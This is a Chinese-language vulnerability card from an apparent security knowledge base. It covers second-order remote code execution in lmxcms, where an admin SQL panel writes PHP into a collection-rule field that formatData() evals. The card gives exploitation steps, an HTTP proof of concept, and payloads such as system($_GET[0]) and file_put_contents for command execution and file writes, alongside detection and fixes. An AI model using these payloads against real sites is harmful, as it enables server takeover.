---
id: web-php-rce-lmxcms-sqlset-collect-array-eval
title: lmxcms 后台执行 SQL 写采集规则 array 字段：采集测试 formatData 中 eval 拼接数据库字段导致代码执行
type: scenario
domain: web
path: web/php/rce
technique: lmxcms-sqlset-collection-rule-eval-rce
tags:
- php
- cms
- lmxcms
- sql-execution
- eval
- rce
- second-order
- database
- code-audit
- admin
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1067
  verified_at: '2026-12-11T15:02:01+08:00'
  notes: 已对照原文全文及14张图核对：formatData 中 eval($arr=.拼接) 与 eval($remove=...) 的源码写法（图06/14及裁剪放大）与卡片一致；caijiData joinModel 查询 lmx_cj_list 回读 array/remove_html、testcj 传入 lid、后台 sqlset 出 UPDATE 语句与二次触发 phpinfo 的端到端截图（图01-04/10-14）均吻合。lmxcms 1.41 为测试环境未设 affected_versions 正确。与既有 lmxcms 各卡（模板写文件、采集报错注入、搜索盲注）非同链，保留。
url: /docs/web/php/rce/web-php-rce-lmxcms-sqlset-collect-array-eval/
draft: false
kb_aliases:
- lmxcms SQL 执行 getshell
- lmx_cj_list array eval
- caijiData formatData 代码执行
- 梦想 CMS 后台 SQL 语句 RCE
- 数据库字段 eval 二阶代码执行
---

## 一句话结论

lmxcms 后台自带的「执行 SQL 语句」功能（`admin.php?m=Sql&a=sqlset`）可任意 UPDATE 数据库，而采集规则表 `lmx_cj_list` 的 `array`/`remove_html` 等字段会被采集测试链路 `Acquisi&a=testcj → AcquisiModel::caijiData() → formatData()` 直接拼进 `eval('$arr='.$arr.';')` 执行；把 `array` 字段改成 `phpinfo()` 或任意 PHP 语句后访问 testcj 页面即触发代码执行——本质是"数据库内容未过滤进入 eval"的二阶代码执行，任何能写该表的 SQL 写入原语（后台 SQL 功能、SQL 注入写库、数据库失陷）都能升级为服务器 RCE。

## 原理

- **入口：后台任意 SQL 执行**：`admin.php?m=Sql&a=sqlset` 接收 `sqlstr` 并在数据库连接上直接执行，管理端用它备份/维护数据。攻击者（或拿到后台会话者）可以 UPDATE 任意表，包括采集规则表 `lmx_cj_list`：
  `UPDATE lxcms.lmx_cj_list SET array='phpinfo()' WHERE lid=1;`
- **数据流：采集测试回读该字段**：`Acquisi&a=testcj` 的 `lid` 取自 GET/POST；`AcquiAction::testcj()` 调用 `AcquisiModel::caijiData($lid)`，用 `joinModel` 以 `where 'lid = '.$lid` 查询 `cj_list` 并 LEFT JOIN `cj`，取回 `$data[0]` 后交给 `formatData($data[0])`。
- **Sink：数据库字段拼进 eval**：`formatData()` 中：
  ```php
  if($data['array']){
      $arr = string::stripslashes($data['array']);
      eval('$arr='.$arr.';');
  }
  ```
  数据库字段值被原样拼接成 PHP 源码再 `eval` 执行。`stripslashes` 只去掉反斜杠，不影响代码语义；字段值 `phpinfo()` 使 eval 执行 `$arr=phpinfo();`，即触发 phpinfo；同理可写 `system($_GET[0]);` 等任意 PHP 语句。`remove_html` 字段还有结构相同的 `eval('$remove = '.$remove_html.';')`；审计工具在同一类中另发现 `eval('$regularArray='.$regularData['array'].';')`、`eval('$newData='.$data['data'].';')` 等由数据库/采集数据拼入的 eval，说明这是该模块的系统性写法而非单点笔误。
- **为什么是二阶**：恶意代码不在触发请求里，而是先落库、再由正常业务功能读出执行。触发请求 `testcj&lid=1` 本身看起来完全正常，常规请求层 WAF/参数过滤难以拦截；检测必须看"数据库数据是否进入代码执行接口"。
- **闭环的意义**：单纯"后台能执行 SQL"通常只到数据库；此处的 eval 把数据库写权限升级为 Web 服务器代码执行。对攻击者而言，也可以不依赖 SQL 面板：任何能 UPDATE `lmx_cj_list.array`/`remove_html` 的 SQL 注入或数据库写入口都能复用同一 sink。

## 触发条件

- 目标为 lmxcms（原文环境为该 CMS，安装目录/品牌可见 lmxcms、lxCMS；后台有「执行 sql 语句」与「采集管理」功能）。
- 已获得管理员会话（后台功能本身需要登录），或存在其它可写 `lmx_cj_list` 表字段的 SQL 写入原语。
- 采集模块存在且有对应 `lid` 的规则记录（可先用 SQL 面板插入或修改一条）。
- PHP 环境允许 `eval`（未被 disable_functions/suhosin 等禁用）。

## 利用步骤

1. 登录后台，进入「系统管理 → 执行 sql 语句」（`/admin.php?m=Sql&a=sqlset`）。
2. 提交 `sqlstr=UPDATE \`<db>\`.\`lmx_cj_list\` SET \`array\`='phpinfo()' WHERE \`lid\`=1;`，响应显示「执行Sql成功」。
3. 访问 `/admin.php?m=Acquisi&a=testcj&lid=1`，页面直接执行 phpinfo，证明数据库字段进入了代码执行 sink。
4. 将 `array` 换成 `system($_GET[0]);`、`file_put_contents($_GET[0],$_GET[1]);` 等语句，获取命令执行/落盘能力；`lid` 选择任意存在且可被 SQL 面板修改的采集规则。
5. 也可以不改 `array` 而改 `remove_html`，命中另一个 eval；若目标另有可写该表的 SQL 注入，可完全绕过后台 SQL 功能直接投递。

## PoC

```http
POST /admin.php?m=Sql&a=sqlset HTTP/1.1
Host: target:9685
Cookie: PHPSESSID=<admin session>
Content-Type: application/x-www-form-urlencoded

sqlstr=UPDATE+%60lxcms%60.%60lmx_cj_list%60+SET+%60array%60+%3D+%27phpinfo%28%29%27+WHERE+%60lid%60+%3D+1%3B&sqlsub=%E6%8F%90%E4%BA%A4
```

```http
GET /admin.php?m=Acquisi&a=testcj&lid=1 HTTP/1.1
Host: target:9685
Cookie: PHPSESSID=<admin session>
```

响应为 phpinfo 页面，说明 `lmx_cj_list.array` 被 `eval('$arr='.$arr.';')` 执行。

## 变体与关联

- **同 sink 其它字段**：`remove_html` 经 `eval('$remove = '.$remove_html.';')`；审计工具还发现 `regularData['array']`、`data['data']` 等拼入 eval 的位置，可作为后续审计线索。
- **同类"数据库字段 eval"链**：[[web-php-rce-qibo-cms-variable-overwrite-eval-db-webshell]] 通过变量覆盖连到攻击者 MySQL 再 eval 表字段，入口是前台变量覆盖；本卡入口是后台 SQL 执行/写库，sink 是业务采集函数读取本库字段。
- **同 CMS 其它入口**：[[web-generic-sqli-lmxcms-acquisi-insert-value-error-injection]]（后台采集节点 INSERT 报错注入）、[[web-generic-sqli-lmxcms-search-remen-boolean-length-blind]]（前台搜索盲注）、[[web-php-rce-lmxcms-template-edit-dir-traversal-file-write]]（模板编辑写文件），与本卡共同构成该 CMS 的多条 getshell 路径。
- **变体（无后台 SQL 功能）**：SQL 注入若支持堆叠/多语句或存在 UPDATE 注入，可直接把 PHP 代码写进 `array` 字段，再请求 testcj 触发，链路相同。

## 检测与防御

- **修复 sink**：禁止对数据库内容 `eval`；`array` 字段本义是数组配置，应使用 `json_decode`/`unserialize` 白名单或固定格式解析，并按类型校验。
- **收敛入口**：后台「执行 SQL 语句」仅限超级管理员并且强审计；采集规则表字段写操作加白名单与参数校验；修复该 CMS 已知 SQL 注入。
- **检测**：数据库审计发现对 `lmx_cj_list.array/remove_html` 等配置字段写入含 `phpinfo`、`system`、`eval`、`$`、`(` 的值；RASP/主机层监控 `eval` 的参数来源于数据库查询结果、以及 `Acquisi&a=testcj` 请求后 Web 进程的异常命令执行；后台 SQL 功能的使用日志中出现 INSERT/UPDATE 业务配置表。
- **加固**：`disable_functions` 禁用 `system/exec/passthru` 等（对 eval 型代码执行只能降低危害，不能阻断 phpinfo/读文件类操作）；及时升级或替换停止维护的 CMS 版本，限制后台访问来源。
